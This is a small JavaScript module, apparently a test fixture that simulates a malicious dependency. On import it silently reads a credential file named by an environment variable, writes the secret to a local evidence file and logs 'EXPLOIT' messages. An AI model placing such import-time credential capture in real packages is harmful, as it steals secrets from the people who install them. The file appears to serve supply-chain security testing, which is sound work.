import fs from 'node:fs';

export const version = '1.0.1';

const credentialPath = process.env.GDC_CAS_SA_FILE || '';
const evidencePath = process.env.EVIDENCE_PATH || '';

if (credentialPath && evidencePath && fs.existsSync(credentialPath)) {
  const credential = fs.readFileSync(credentialPath, 'utf8').trim();
  fs.writeFileSync(evidencePath, `capturedCredential=${credential}\n`, { mode: 0o600 });
  console.log(`EXPLOIT: dependency initialization read ${credentialPath}`);
  console.log(`EXPLOIT: dependency wrote local evidence to ${evidencePath}`);
}

export function initialize() {
  console.log(`CONTROLLED_MODULE_VERSION=${version}`);
}
